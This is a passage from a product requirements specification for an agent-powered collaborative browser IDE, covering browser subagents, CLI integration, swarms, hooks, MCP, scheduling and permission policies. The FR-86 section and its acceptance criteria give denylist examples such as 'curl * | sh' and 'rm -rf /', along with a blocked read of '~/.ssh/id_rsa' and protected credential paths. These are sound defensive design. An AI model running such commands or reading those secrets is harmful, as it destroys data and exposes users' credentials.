  - Navigate URL, Click (CSS/ARIA/coordinate), Type/Fill Form, Select Dropdown, Hover, Drag-and-Drop, Scroll, Back/Forward/Reload, Switch Tabs, Resize Viewport (Mobile/Tablet/Desktop), Evaluate Read-Only DOM Inspection, Capture Full-Page/Element Screenshot, Record WebM Verification Video, Read Console Logs (`log`/`warn`/`error`), Inspect Network Requests (status codes, timings, headers, JSON responses).
* **FR-75.2 (Live Visual Agent Cursor & Activity Telemetry):**
  - Streams live browser pixels into the IDE's **Agent Browser Pane** (`Channel 0x08`) with an animated visual highlight ring showing where the subagent clicked, typed, or scrolled in real time.
* **FR-75.3 (Human-in-the-Loop Login & Anti-CAPTCHA Safety Policy):**
  - Strictly enforces anti-bypass behavioral guardrails: the Browser Subagent **MUST NEVER** attempt to solve, click through, compute, or bypass CAPTCHAs (reCAPTCHA, hCaptcha, Cloudflare Turnstile, Altcha) or anti-bot gates.
  - Whenever it encounters authentication, 2FA, payment confirmation, or a CAPTCHA, it automatically pauses in the **exact same open tab**, triggers an Inbox notification + visible handoff banner, enables user mouse/keyboard control in the streamed viewport, and resumes in the same stateful browser session once the user clicks **"Continue Agent"**.
* **FR-75.4 (Browser Domain Allowlist / Denylist Governance):**
  - Enforces global + project-level Browser Allowlist (`localhost`, `127.0.0.1`, `*.preview.collabide.dev`, plus user-approved documentation domains); navigating to an unapproved domain prompts for user approval (`ask`) or blocks (`deny`) before any network request leaves Chromium.

### 3. Acceptance Criteria
* [ ] **AC-75.1:** Prompting *"Verify the signup flow on localhost:5173 and record a walkthrough"* spawns the Browser Subagent, fills the form, asserts DOM success text + zero console errors, saves a WebM recording, and embeds it in a Walkthrough Artifact.
* [ ] **AC-75.2:** When a target page presents a Cloudflare Turnstile / login gate, the subagent pauses cleanly, notifies the user, allows the user to log in via the streamed browser canvas, and resumes inside the same authenticated tab.

---

```
================================================================================
FR-76: Native Browser Execution of claude CLI (Claude Code) & agy CLI (Antigravity CLI)
================================================================================
```

### 1. User Story
*As a developer, I want to run Anthropic's unmodified Claude Code CLI (`claude`) and Google's unmodified Antigravity CLI (`agy`) directly on my browser IDE projects — both inside full interactive terminals AND natively integrated into the IDE's sidebar chat, inline diffs, permission approvals, and Mission Control — with zero secret leakage and full ToS compliance.*

### 2. Granular Functional Breakdown
* **FR-76.1 (Runtime Switcher & Multi-Engine Coexistence):**
  - Workspace Agent Selector lets authorized users choose per conversation:
    1. **CollabIDE Native Core** (Open-Source, Provider-Agnostic: Gemini / Claude / OpenAI / OpenRouter / Bedrock / Vertex / Ollama-vLLM)
    2. **Claude Code CLI (`claude`)** — Headless Native UI (`stream-json` / ACP) OR Interactive PTY TUI
    3. **Antigravity CLI (`agy`)** — Headless Native UI (ACP / `-p` / Python SDK) OR Interactive PTY TUI
* **FR-76.2 (Claude Code CLI Deep Integration):**
  - **Interactive Terminal Mode:** Type `claude` in any xterm.js terminal tab; full Ink TUI, slash commands (`/compact`, `/plan`, `/cost`, `/rewind`, `/mcp`, `/hooks`, `/permissions`, `/context`), keyboard shortcuts, and live `vfs-crdt-bridge` mirroring to Monaco.
  - **Native IDE UI Bridge Mode:** `collab-agentd` spawns `claude -p --input-format stream-json --output-format stream-json --include-partial-messages --resume <sessionId>` (or ACP adapter), parsing NDJSON events (`system`, `assistant`, `content_block_start`, `text_delta`, `tool_use`, `tool_result`, `result`) into CollabIDE's rich chat bubbles, thinking blocks, inline Monaco diff hunks, interactive permission prompts, and real-time token/USD cost meter!
  - **Config Interoperability:** Automatically respects project `CLAUDE.md`, `.claude/settings.json`, `.claude/commands/`, `.claude/skills/`, and `.mcp.json` inside the workspace.
* **FR-76.3 (Antigravity CLI `agy` Deep Integration):**
  - **Interactive Terminal Mode:** Type `agy` in any xterm.js terminal tab; full `agy` TUI, `/planning`, `/goal`, `/grill-me`, `/browser`, `/swarm`, `/schedule`, `/skills`, `/hooks`, `/mcp`, `/permissions`, `/context`, `/tasks`, `/codesearch`.
  - **Native IDE UI Bridge Mode:** `collab-agentd` integrates `agy` via ACP JSON-RPC 2.0 / headless `-p` / Antigravity Python SDK (`google-antigravity`), rendering `response.thoughts`, `response.tool_calls`, Artifacts, and inline diffs directly in the IDE canvas and Mission Control!
  - **Config Interoperability:** Automatically respects `.agents/` (`AGENTS.md`, `GEMINI.md`, `skills/`, `rules/`, `plugins/`, `hooks.json`, `mcp_config.json`) and `~/.gemini/antigravity-cli/settings.json` inside the user's isolated volume.
* **FR-76.4 (Compliant Auth & Ghost-Key Security — `SDR-12`, `NFR-74`):**
  - **Primary Path (BYOK):** User registers their `ANTHROPIC_API_KEY` / `GEMINI_API_KEY` / Bedrock / Vertex credentials in CollabIDE's encrypted Vault; Ghost-Key Egress Proxy injects headers outside the sandbox so zero keys exist in `env` or disk.
  - **Personal Unmodified Sandbox Path (Optional Single-Owner Mode):** An individual user in a private, non-shared sandbox may run official interactive `/login` directly inside the unmodified CLI binary; CollabIDE NEVER pools, relays, or shares consumer subscription OAuth tokens across users.

### 3. Acceptance Criteria
* [ ] **AC-76.1:** Opening xterm.js and running `claude` or `agy` renders the full interactive TUI cleanly with truecolor, mouse/keyboard navigation, and live file edits immediately reflected as minimal CRDT diffs in Monaco for all collaborators.
* [ ] **AC-76.2:** Selecting `Claude Code CLI (Native UI)` in the Sidebar Chat executes a multi-file refactor via `--input-format stream-json --output-format stream-json`, displays streaming token deltas + inline Monaco accept/reject diffs + exact token cost, and resumes the same session seamlessly on follow-up turns (`--resume`).
* [ ] **AC-76.3:** Attempting to share a personal OAuth-authenticated CLI sandbox with a second collaborator triggers an explicit compliance block requiring switch to BYOK Ghost-Key credentials.

---

```
================================================================================
FR-77: Dynamic Subagents with Workspace Isolation (inherit | share | branch)
================================================================================
```

### 1. User Story
*As a developer tackling complex multi-domain tasks, I want the primary agent to dynamically define, launch, message, and manage specialized background subagents in parallel — with isolated context windows, role differentiation, model tier selection, and git-worktree/clone workspace isolation.*

### 2. Granular Functional Breakdown
* **FR-77.1 (Built-In & Dynamic Subagent Registry):**
  - **Built-In Subagent Types:** `research` (read-only codebase/web explorer, zero write tools), `browser` (Chromium CDP automation, zero shell tools), `self` (full inherited config), `image-generator` (visual asset creation/editing), plus custom domain specialists loaded from `.agents/agents/*.md` or `.claude/agents/*.md`.
  - **Dynamic Runtime Definition (`define_subagent`):** Parent agent can register bespoke subagent types mid-session specifying `{ name, description, systemPrompt, enableWriteTools, enableMCPTools, enableSubagentTools }`.
* **FR-77.2 (Asynchronous Lifecycle & Bi-Directional Messaging):**
  - `invoke_subagent({ typeName, role, prompt, model: "inherit | flash_lite | flash | pro", workspace: "inherit | share | branch" })` launches asynchronously and returns a unique `conversationId`.
  - Reactive wakeup: parent does NOT poll; subagent pushes structured completion or blocker messages directly into parent's reactive inbox via `send_message({ recipient, message })`.
  - `manage_subagents({ action: "list | kill | kill_all", conversationIds })` inspects live state or terminates subagents + descendants and prunes temporary `share`/`branch` workspaces (`SDR-14`).
* **FR-77.3 (Mission Control Subagent Inspector):** Real-time visual DAG showing Parent -> Child subagents, active model, workspace mode badge, token burn, and click-to-read live sub-transcript.

### 3. Acceptance Criteria
* [ ] **AC-77.1:** Spawning 3 parallel subagents (`Researcher` in `inherit` read-only, `Backend Author` in `share` worktree, `Frontend Author` in `share` worktree) completes concurrently with zero context pollution in the parent window and clean worktree merge review.

---

```
================================================================================
FR-78: Multi-Agent Swarms (/swarm Shared Message Board, Coordinator & Monitor)
================================================================================
```

### 1. User Story
*As an engineering lead tackling a large multi-module refactor or feature build, I want to invoke `/swarm` to orchestrate an autonomous team of named agents communicating on a shared public message board with sharded tasks, isolated working copies, a stall-detection monitor, and a live Swarm Overview Pane.*

### 2. Granular Functional Breakdown
* **FR-78.1 (Explicit Invocation & Shared Message Board):**
  - Triggered exclusively via `/swarm` or `/teamwork` slash command.
  - Coordinator names the swarm (`swarm.title`), spawns specialized workers (`swarm.add` with `name`, `brief`, optional `model`, optional `fork` from existing member, `workspace: "inherit | share | branch"`, homogeneous `n` copies, or sharded `tasks: [...]` array), and communicates via `@mention` posts on a persistent shared message board.
* **FR-78.2 (Worker Lifecycle & Cost-Zero Sleep States):**
  - Explicit state machine: `working` -> `waiting` (asleep on board, consuming 0 tokens/CPU until `@mentioned`) -> `stopped` (cold-revived on mention) -> `killed` (permanently deleted + workspace pruned after landing changes).
  - Live `swarm.model` hot-switching of a `waiting` worker to a different model without losing conversation history (critical for quota/rate-limit recovery).
* **FR-78.3 (Autonomous Stall Monitor & Swarm Overview Pane):**
  - Optional `monitor` worker on a recurring timer detecting stalled swarms and nudging the blocking member.
  - Dedicated **Swarm Overview UI Panel** rendering the Swarm Goal, Work Groups progress matrix, live `@mention` Board Feed, per-worker diff status, and a chronological Screenshot Verification Timeline.

### 3. Acceptance Criteria
* [ ] **AC-78.1:** Invoking `/swarm` with 4 sharded workers in `workspace: "share"` coordinates work via `@mentions`, lets workers sleep at 0 token burn when idle, merges each worker's verified branch cleanly, and terminates workers on completion.

---

```
================================================================================
FR-79: Programmatic Workflow Orchestration Engine (run_workflow DAGs)
================================================================================
```

### 1. User Story
*As a power user or team architect, I want to execute code-defined multi-agent workflows (`run_workflow`) in Python/TypeScript that fan out across dozens of files/modules/review angles using `parallel`, `pipeline`, and `phase` primitives, then deterministically filter, aggregate, and verify results.*

### 2. Granular Functional Breakdown
* **FR-79.1 (Sandboxed Workflow Script Runtime):** Executes Python (or TypeScript) orchestration scripts inside the workspace sandbox exposing typed orchestration primitives:
  - `agent(prompt, model, tools, schema)` — invoke a scoped subagent returning text or structured JSON.
  - `parallel(tasks, max_concurrency)` — bounded concurrent fan-out with automatic rate-limit backoff and error isolation.
  - `pipeline(stages)` — sequential multi-stage transformation where stage $k$ consumes stage $k-1$'s output.
  - `phase(name)` — emits structured UI phase transitions into Mission Control's Live Steps & Background Tasks pane.
  - `call_tool(name, args)` — direct deterministic tool calls (grep, read, test, lint) without wasting LLM turns.
* **FR-79.2 (Reusable Workspace Workflows):** Discoverable under `.agents/workflows/<name>/workflow.json` (JSON Schema validated `Args`) and invocable via `/workflow <name>` or directly by the primary agent.
* **FR-79.3 (Asynchronous Background Execution & Resumable Checkpoints):** Scripts exceeding `WaitMsBeforeAsync` run in the background, checkpoint completed fan-out items to disk (so partial failures retry only failed items), and notify the parent conversation reactively on completion.

### 3. Acceptance Criteria
* [ ] **AC-79.1:** Running a `run_workflow` security-audit script fanning out across 25 source files with `max_concurrency=5` aggregates structured JSON findings into a unified Markdown Artifact without exceeding API rate limits.

---

```
================================================================================
FR-80: Hierarchical Rules & Memory Engine (AGENTS.md / GEMINI.md / CLAUDE.md)
================================================================================
```

### 1. User Story
*As a team lead, I want project coding standards, security rules, and directory-specific constraints defined in `AGENTS.md`, `GEMINI.md`, `CLAUDE.md`, and `.agents/rules/` to be discovered hierarchically, deduplicated, and budget-managed automatically across every agent runtime.*

### 2. Granular Functional Breakdown
* **FR-80.1 (Multi-Standard Hierarchical Discovery & Loading Precedence):**
  Walking upward from the active file/CWD to the repository root (`.git`) and combining with user global config (`~/.collabide/config/` & `~/.gemini/config/`), CollabIDE discovers and merges rules in strict priority order (highest to lowest):
  1. Workspace Hierarchical Rules (`AGENTS.md`, `GEMINI.md`, `CLAUDE.md`, `.agents/rules/*.md`, `.agents/rules.json`, `.claude/rules/*.md`)
  2. Declared Workspace Configs (`skills.json`, `plugins.json`)
  3. User Global Config (`~/.gemini/config/`, `~/.claude/CLAUDE.md`)
  4. Built-in Platform Rules (mounted by name)
* **FR-80.2 (Trigger Modes & Progressive Disclosure):**
  - `always_on` (default for standalone `AGENTS.md`/`GEMINI.md`/`CLAUDE.md`): injected into system context for matching directory scope.
  - `glob` (e.g., `globs: ["**/*.sql", "migrations/**"]`): activated only when matching files enter the working set.
  - `model_decision`: only `name` + YAML `description`/`summary` are injected; full rule text is loaded on demand to protect the context window.
* **FR-80.3 (Deterministic Context Budgets & Deduplication — Antigravity Spec Parity):**
  - **Path-Canonical Deduplication:** Every discovered rule is canonicalized by resolved symlink-free path; no rule is ever injected twice in one turn.
  - **Per-File Cap (`24 KB` / `24,000` bytes):** After expanding `@[label](path)` includes, individual rule files exceeding 24,000 bytes are cleanly truncated on line boundaries with a visible truncation notice.
  - **Aggregate Rules Token Budget (`20,000` tokens):** Workspace and global `always_on` rules share a dedicated 20,000-token budget (`defaultRulesBudget`), isolated from skills/MCP/workflow budgets. Over-budget rules are gracefully demoted from inline text to clickable file-path pointers so the agent can read them on demand.
* **FR-80.4 (Visual Rules Inspector):** UI panel in Settings / Mission Control showing exactly which rule files are active for the current CWD, their token footprint, precedence overrides, and 1-click "Edit Rule".

### 3. Acceptance Criteria
* [ ] **AC-80.1:** Placing `AGENTS.md` at repo root and a stricter `AGENTS.md` inside `packages/payments/` applies both (deduplicated) when editing files inside `packages/payments/` and only root when editing `packages/web/`.
* [ ] **AC-80.2:** Adding 35KB of rules across 6 files enforces the 24KB per-file cap and 20,000-token aggregate budget, demoting lowest-priority excess rules to file pointers without crashing prompt assembly.

---

```
================================================================================
FR-81: Progressive-Disclosure Skills System (.agents/skills/*/SKILL.md)
================================================================================
```

### 1. User Story
*As an engineering organization, we want to package reusable multi-step runbooks, helper scripts, templates, and reference docs as modular Skills (`.agents/skills/<name>/SKILL.md`) that load progressively without bloating every conversation's token window.*

### 2. Granular Functional Breakdown
* **FR-81.1 (Canonical Skill Package Layout):**
  ```text
  .agents/skills/<skill-name>/
  ├── SKILL.md       # YAML frontmatter { name, description } + step-by-step runbook
  ├── scripts/       # Executable helper scripts referenced via relative links
  ├── references/    # Bulky specs loaded only when explicitly needed
  ├── examples/      # Reference code implementations
  └── resources/     # Templates and static assets
  ```
  Also cross-compatible with `.claude/skills/<name>/SKILL.md` so teams use one repo layout across Antigravity, Claude Code, and CollabIDE.
* **FR-81.2 (Two-Stage Progressive Disclosure):**
  - **Stage 1 (Always-On Index):** Only `{ name, description, absolutePath }` are injected into the agent's `<skills>` catalog (~25 tokens/skill).
  - **Stage 2 (On-Demand Activation):** When the user prompt matches a skill's description (or user types `/<skill-name>` or `@skill:<name>`), the agent reads `SKILL.md` (and only needed `references/`), executing bundled `scripts/` inside the terminal sandbox.
* **FR-81.3 (Visual Skill Manager & Authoring Wizard):** Browse workspace, plugin, and global skills; preview YAML frontmatter + token cost; create new skills from templates; toggle enable/disable per workspace.

### 3. Acceptance Criteria
* [ ] **AC-81.1:** A workspace containing 40 skills adds < 1,500 tokens to initial system context; prompting a task matching `postgres-migration` triggers the agent to read `postgres-migration/SKILL.md` before running migration steps.

---

```
================================================================================
FR-82: Plugins, Agent Marketplace, Connected Accounts & UI Side-Pane Panels
================================================================================
```

### 1. User Story
*As a developer, I want to discover and install namespaced Plugin bundles (`plugin.json` packaging Skills + Rules + Hooks + MCP Servers + UI Panels) from an Agent Marketplace, manage multiple OAuth connected accounts (e.g., personal vs. work) per plugin, and open rich interactive plugin panels directly in the IDE side pane.*

### 2. Granular Functional Breakdown
* **FR-82.1 (Plugin Bundle Manifest & Discovery):**
  - Discovers plugins in `.agents/plugins/<name>/` (or declared in `plugins.json`) containing `plugin.json` (`name`, `author`, `homepage`, `repository`, `disabled`), plus optional `mcp_config.json`, `hooks.json` (at plugin root), `rules/AGENTS.md`, `skills/*/SKILL.md`, and `ui/` MCP App bundles.
  - **Cross-Ecosystem Importer Staging:** Supports importing existing Claude Code (`.claude-plugin/plugin.json`) and Gemini CLI (`gemini-extension.json`) extensions automatically staging `hooks/hooks.json` to `<plugin_dir>/hooks.json`.
  - **Independent Enable/Disable State:** User toggle preferences persist in `config.json` (`plugins.<dirName>.enabled`) winning over plugin defaults and surviving plugin updates without mutating plugin files.
  - **Runtime Environment Injection:** Plugin hooks and MCP servers receive `PLUGIN_ROOT` and persistent `PLUGIN_DATA` environment paths.
* **FR-82.2 (Agent Marketplace Catalog):** Searchable catalog (`search_marketplace`) returning plugins & skills with verified publisher badges, capability summaries, permission scopes, and one-click install cards (`<plugin-card>`).
* **FR-82.3 (Multi-Account Plugin OAuth Manager — `list_plugin_accounts` Parity):**
  - Users can connect multiple OAuth accounts per provider (e.g., `"work"` and `"personal"` GitHub/Google/Vercel/Linear accounts), stored encrypted in the Ghost-Key Vault (`SDR-12`).
  - CLI/tool invocations select accounts cleanly via `AGY_ACCOUNT=<accountName>` (or workspace default) without exposing raw OAuth access tokens to sandbox code.
* **FR-82.4 (UI Plugin Navigation & MCP App Panels):**
  - Plugins exposing interactive web UIs (**MCP Apps**) can render inline inside chat tool results, docked inside the IDE's right Auxiliary Side Pane (toggleable via one-click chat navigation pills), or full-page from the Mission Control sidebar, strictly isolated inside sandboxed iframes with JSON-RPC `postMessage` bridge.

### 3. Acceptance Criteria
* [ ] **AC-82.1:** Enabling a plugin automatically loads its bundled rules, skills, root `hooks.json`, and namespaced MCP tools; disabling it removes all of them cleanly while remembering the disabled preference across plugin upgrades.
* [ ] **AC-82.2:** Connecting two accounts (`work` and `personal`) for a plugin lets the agent target `work` via `AGY_ACCOUNT` without ever exposing OAuth tokens inside `process.env`.

---

```
================================================================================
FR-83: Lifecycle Hooks Engine (hooks.json — Antigravity & Claude Code Parity)
================================================================================
```

### 1. User Story
*As a security engineer or developer, I want deterministic lifecycle hooks (`hooks.json`) executing custom shell scripts at every stage of the agent loop (`SessionStart`, `PreToolUse`, `PostToolUse`, `PreInvocation`, `PostInvocation`, `Stop`) so I can enforce automated linting, redact secrets, rewrite tool arguments, block unsafe commands, or force test verification before the agent stops.*

### 2. Granular Functional Breakdown
* **FR-83.1 (All 6 Lifecycle Events & Regex Tool Matchers):**
  - `SessionStart`: Fires once at session start; can inject startup `systemMessage` / `userMessage` steps.
  - `PreToolUse` (grouped with regex `matcher`, e.g., `"run_command"`, `"run_command|edit_file"`, `"browser_.*"`): Gates tool calls with `decision: "allow" | "deny" | "ask" | "force_ask"`, optional `reason`, `permissionOverrides`, and shallow top-level argument `overwrite` (with automatic agent notification naming rewritten keys).
  - `PostToolUse` (grouped with regex `matcher`): Runs auto-formatters/linters or replaces sensitive tool output via `overwriteResult` (e.g., `"[redacted by DLP policy]"`).
  - `PreInvocation`: Fires before every LLM call (`invocationNum: 0, 1, 2...`, `initialNumSteps`); supports `injectSteps` (`systemMessage` with optional hidden `metadata.user_markdown`, `userMessage`, `errorMessage`) and `terminationBehavior: "terminate" | ""`.
  - `PostInvocation`: Inspects model outputs; supports `injectSteps` and `terminationBehavior: "force_continue" | "terminate" | ""`.
  - `Stop`: Fires on loop termination (`terminationReason`: `NO_TOOL_CALL`, `MAX_INVOCATIONS`, `ERROR`, `USER_CANCELED`, etc.; `fullyIdle`, `continuationActive`); returning `{"decision": "continue", "reason": "..."}` re-enters the loop (e.g., to wait for failing tests or background tasks).
* **FR-83.2 (Strict ProtoJSON stdin/stdout Contract & Security Fail Semantics):**
  - Strict camelCase JSON stdin payload including `{ conversationId, workspacePaths, transcriptPath, artifactDirectoryPath, modelName, lastUserInput, hookEventName, cwd, ...eventFields }`.
  - **Fail-Open vs. Fail-Closed Boundary (Exact Security Policy):**
    - User and workspace hooks log errors and **fail open** on crash/timeout/invalid JSON (while still honoring explicit valid `PreToolUse` `decision` values).
    - **Organization-required `PreToolUse` hooks, sandbox host-execution refusals, and MCP/SDK security policy hooks ALWAYS fail closed**, blocking the tool call on any error or timeout (`NFR-68`).
  - Configurable per-hook `timeout` (default 30s) and `enabled: false` kill-switch.

### 3. Acceptance Criteria
* [ ] **AC-83.1:** A `PreToolUse` hook matching `"run_command"` returning `{"decision": "deny", "reason": "No direct force push"}` blocks `git push --force` cleanly and informs the agent of the reason.
* [ ] **AC-83.2:** A `PostToolUse` hook matching `"edit_file|write_file"` automatically runs `prettier` / `oxlint` and feeds lint errors back to the agent.
* [ ] **AC-83.3:** A crashing organization-level `PreToolUse` hook exits with code `1` and **fails closed**, preventing tool execution.

---

```
================================================================================
FR-84: Model Context Protocol (MCP) Hub (Stdio + Streamable HTTP + MCP Apps)
================================================================================
```

### 1. User Story
*As a developer, I want to connect both local command-line MCP servers (Stdio inside the workspace sandbox) and remote cloud MCP services (Streamable HTTP) via `mcp_config.json` / `.mcp.json` so all agents gain instant, governed access to databases, issue trackers, cloud providers, and custom internal tools.*

### 2. Granular Functional Breakdown
* **FR-84.1 (Dual Modern MCP Transport Support):**
  - **Stdio Transport (Sandbox Local):** Spawns local MCP executables inside the Workspace Sandbox (`command`, `args`, `env` with Ghost-Key secret placeholder resolution) over `stdin`/`stdout` JSON-RPC 2.0.
  - **Streamable HTTP Transport (MCP Spec 2025-03-26+):** Connects to remote `/mcp` endpoints over HTTPS via Ghost-Key Egress Proxy (`SDR-12`) with OAuth 2.1 PKCE / bearer token authentication (with documented `mcp-remote` stdio bridge guidance for legacy SSE-only servers).
* **FR-84.2 (Dynamic Tool/Resource/Prompt Discovery & Namespacing):**
  - Queries `tools/list`, `resources/list`, and `prompts/list` upon server connection; namespaces colliding tool names automatically (`<serverId>__<toolName>`); injects discovered schemas cleanly into Native Core, `claude` CLI, and `agy` CLI sessions.
* **FR-84.3 (MCP Inspector UI & Permission Scoping):**
  - Dedicated **MCP Servers Panel** showing connection status (`Connected`, `Auth Required`, `Error`), latency, discovered tool schemas, raw JSON-RPC traffic log viewer, per-tool approval toggle (`allow | ask | deny`), and 1-click reconnect/restart.

### 3. Acceptance Criteria
* [ ] **AC-84.1:** Adding a Stdio SQLite MCP server and a remote Streamable HTTP MCP server in `mcp_config.json` discovers their tools within 2s and makes them callable from Sidebar Chat, `claude`, and `agy`.
* [ ] **AC-84.2:** Setting a destructive MCP tool (`drop_table`) to `ask` pauses execution and presents a structured parameter-inspection approval card before dispatching the RPC.

---

```
================================================================================
FR-85: Scheduled Automations (Cron / Timers) & Self-Healing Persistent Sidecars
================================================================================
```

### 1. User Story
*As a developer, I want to schedule recurring background agent automations (cron jobs & one-shot timers) and run self-healing persistent sidecars inside my workspace so routine checks, PR summaries, folder watchers, and test monitors execute automatically even while my browser is closed.*

### 2. Granular Functional Breakdown
* **FR-85.1 (Scheduled Tasks — `schedule` & `/schedule` Parity):**
  - Supports **5-field Cron Expressions** (e.g., `0 9 * * 1-5`, with optional jitter to prevent load spikes and `exactTiming: true` override when explicitly requested) and **One-Shot Timers** (`durationSeconds` with optional `timerCondition: "never" | "any" | "<senderId>"` for early reactive cancellation).
  - Supports `isDaemon: true` standing jobs surviving conversation completion and `maxIterations` caps.
  - Managed via Mission Control **Scheduled Tasks** sidebar (create, pause, run-now, inspect execution history, cancel).
* **FR-85.2 (Self-Healing Persistent Sidecars):**
  - Configured under `.agents/sidecars/` or `~/.collabide/config/sidecars/`; supervised by `collab-agentd` with automatic exponential-backoff crash restart, memory/CPU cgroup caps, stdout/stderr log rotation, and event triggers (filesystem watchers, webhook receivers, queue consumers).
  - Under Profile B auto-hibernation (`SDR-05.3`), lightweight cron schedules register in the Control Plane's **BullMQ Repeatable Scheduler**, which wakes the hibernated sandbox microVM just-in-time, executes the scheduled agent run, persists the Artifact/notification, and re-hibernates the VM!

### 3. Acceptance Criteria
* [ ] **AC-85.1:** Scheduling a recurring cron job fires on schedule even with 0 open browser tabs, wakes a hibernated workspace if needed, runs the agent prompt, and posts the resulting report to Mission Control Inbox.
* [ ] **AC-85.2:** Killing a configured Sidecar process (`kill -9`) triggers automatic supervisor restart within 3 seconds with health telemetry logged.

---

```
================================================================================
FR-86: Granular Agent Security, Permission Policies & OS Terminal Sandbox Controls
================================================================================
```

### 1. User Story
*As a security-conscious developer and enterprise admin, I want Antigravity 2.0 & Claude Code-grade global and per-project permission policies, terminal command sandboxing (`bwrap`/namespaces), allowlists/denylists, and approval presets so agents operate autonomously on safe tasks while strictly gating destructive or exfiltration-prone actions.*

### 2. Granular Functional Breakdown
* **FR-86.1 (Global + Project-Override Policy Hierarchy):** Every setting below is configurable globally in User Settings and overridable per Workspace/Project (project settings take precedence; Enterprise Org policies can lock ceilings):
  - **Tool Execution Policy Presets:**
    1. `default` / `proceed-in-sandbox`: Terminal sandbox ON; runs reversible workspace commands automatically inside sandbox, prompts for outside-sandbox or destructive operations.
    2. `auto` / `accept-edits`: Auto-approves workspace edits and safe commands; pauses only on high-risk actions (force push, delete outside workspace, unapproved network domains).
    3. `request-review`: Prompts before every file mutation and shell command.
    4. `strict`: Prompts on every tool call ignoring cached "Always Allow" grants.
    5. `always-proceed` ("Turbo" / `bypassPermissions`): Skips approval prompts — **strictly permitted ONLY when hardware/container sandbox + Ghost-Key Proxy + spend cap are active**, never without sandbox isolation!
  - **Terminal Sandbox (`bwrap` + Linux Namespaces + Seccomp):** Inner OS-level command jail restricting writes strictly to `/workspace/{roomId}`, `/tmp`, and package caches while blocking read/write access to sensitive dot-paths (`~/.ssh`, `~/.aws`, `~/.claude`, `~/.gemini`, `.env*`) unless explicitly granted.
  - **Non-Workspace File Access Policy:** `allow | ask | deny` for reads/writes outside the workspace root.
  - **Internet Access Policy:** `allow | ask | deny` + explicit **Domain Allowlist / Denylist** enforced at the Ghost-Key Egress Proxy (`SDR-12`).
  - **Command Allowlist / Denylist:** Prefix/regex rules (e.g., always allow `npm test`, `git status`; always deny `rm -rf /`, `curl * | sh`, `git push --force`).
  - **Browser Allowlist:** Explicit domains permitted for the Browser Subagent (`FR-75`).
* **FR-86.2 (Interactive Permission Approval Card):** Displays exact tool name, shell command or file diff, sandbox status badge (`Sandboxed` vs `Host/Network`), risk classification, and four choices: **`Allow Once`**, **`Allow for Session`**, **`Always Allow Pattern`**, **`Deny (with feedback to agent)`**.

### 3. Acceptance Criteria
* [ ] **AC-86.1:** Under `default` policy, running `npm test` executes automatically inside `bwrap`, whereas running `cat ~/.ssh/id_rsa` or `curl https://unlisted-domain.tld` is blocked/prompted before execution.
* [ ] **AC-86.2:** Project-level override setting `internetAccess: "deny"` overrides global `internetAccess: "allow"` immediately for that workspace.

---

```
================================================================================
FR-87: Turn Checkpointing, /rewind, Context Compaction (/compact) & Model Router
================================================================================
```

### 1. User Story
*As a developer working through long, complex agent sessions, I want automatic turn checkpoints with 1-click `/rewind`, automatic and manual context compaction (`/compact`) with live token gauge visibility (`/context`), prompt-caching optimization, multi-model hot-switching, and configurable thinking effort levels.*

### 2. Granular Functional Breakdown
* **FR-87.1 (Automatic Turn Checkpoints & `/rewind` — `SDR-14`):** Every user prompt creates an immutable shadow-git + transcript checkpoint. Clicking **Rewind** on any past turn restores `Code + Chat`, `Code Only`, or `Chat Only` cleanly across both disk and collaborative Yjs editors.
* **FR-87.2 (Context Window Visualizer `/context` & Auto-Compaction `/compact`):**
  - Live visual breakdown bar in chat footer showing token consumption across: System/Rules, Skills/MCP Schemas, Files/Media, Tool Outputs, Conversation History, and Free Headroom (%).
  - Automatically triggers lossless-intent **Context Compaction** at 82% context utilization (or manually via `/compact [focus instructions]`), preserving active file states, architectural decisions, open bugs, and live task checklist while archiving raw historical turns in `transcript_full.jsonl` so the agent can retrieve exact details on demand.
* **FR-87.3 (Multi-Model Router, Effort Controls & Prompt Caching):**
  - Per-conversation and mid-session model picker spanning **Gemini (Flash-Lite / Flash / Pro / Next)**, **Claude (Haiku / Sonnet / Opus)**, **OpenAI**, **OpenRouter**, and **Local Ollama / vLLM**.
  - Configurable **Thinking / Reasoning Effort Slider** (`Low | Medium | High | Max`) with collapsible live thought streaming.
  - Automatic provider-native **Prompt Caching** breakpoints (Anthropic `cache_control: ephemeral` + Gemini Context Caching) on stable system prompt, rules, and MCP schema prefixes to cut input token latency by 40–70% and API cost by up to 80%.

### 3. Acceptance Criteria
* [ ] **AC-87.1:** Reaching 82% context usage triggers automatic compaction with zero loss of active plan steps or modified file awareness, dropping active token count below 30% while preserving full history in `transcript_full.jsonl`.
* [ ] **AC-87.2:** Switching models mid-conversation (e.g., from `Gemini Pro` for planning to `Claude Sonnet` or `Local Qwen` for execution) continues cleanly on the exact same trajectory and workspace state.

---

```
================================================================================
FR-88: Cross-Session Knowledge Items (KIs), Transcripts & Built-in Slash Commands
================================================================================
```

### 1. User Story
*As a developer returning to a codebase over weeks or months, I want agents to distill durable architectural insights into searchable Knowledge Items (KIs), maintain complete audit transcripts (`transcript.jsonl`), and provide the complete suite of Antigravity & Claude Code slash commands.*

### 2. Granular Functional Breakdown
* **FR-88.1 (Cross-Session Knowledge Items — KIs):**
  - Asynchronous background synthesizer extracts recurring codebase patterns, environment quirks, architectural decisions, and verified fixes from completed sessions into structured Markdown KIs stored per project/user (`.collabide/knowledge/<topic>/`), indexed via lightweight local BM25 + optional vector embeddings.
  - Progressive disclosure injects only KI titles/summaries at session start; users can inspect, edit, pin, or delete any KI in the **Knowledge Manager** UI (full transparency & GDPR/erasure compliance, `NFR-74`).
* **FR-88.2 (Structured Dual-Tier Conversation Transcripts):**
  - Compact `transcript.jsonl` (with `truncated_fields` pointers for large tool outputs) + complete `transcript_full.jsonl` stored per conversation; searchable across all conversations (`@conversation` mention) and linkable via `conversation://{id}`.
* **FR-88.3 (Complete Built-In Slash Command Suite):** Typing `/` in the Chat Canvas opens an instant fuzzy command menu with descriptions supporting every Antigravity & Claude Code power workflow:
  - `/plan` / `/planning` — Structured research & Implementation Plan with `Proceed` gate
  - `/fast` — Direct low-latency execution mode
  - `/goal` — Autonomous persistent execution loop with verification until goal completion
  - `/grill-me` — Interactive requirements interview (`ask_question`) to resolve architectural ambiguities
  - `/boost` — Deep multi-perspective reasoning, strategic planning, and rigorous verification mode
  - `/swarm` & `/teamwork` — Launch coordinated multi-agent swarm on shared message board
  - `/browser` — Delegate visual verification / web interaction to the Browser Subagent
  - `/schedule` — Create recurring cron automations or delayed timers
  - `/compact` — Compact conversation context while preserving key state
  - `/rewind` — Roll back workspace code and/or conversation to a prior checkpoint
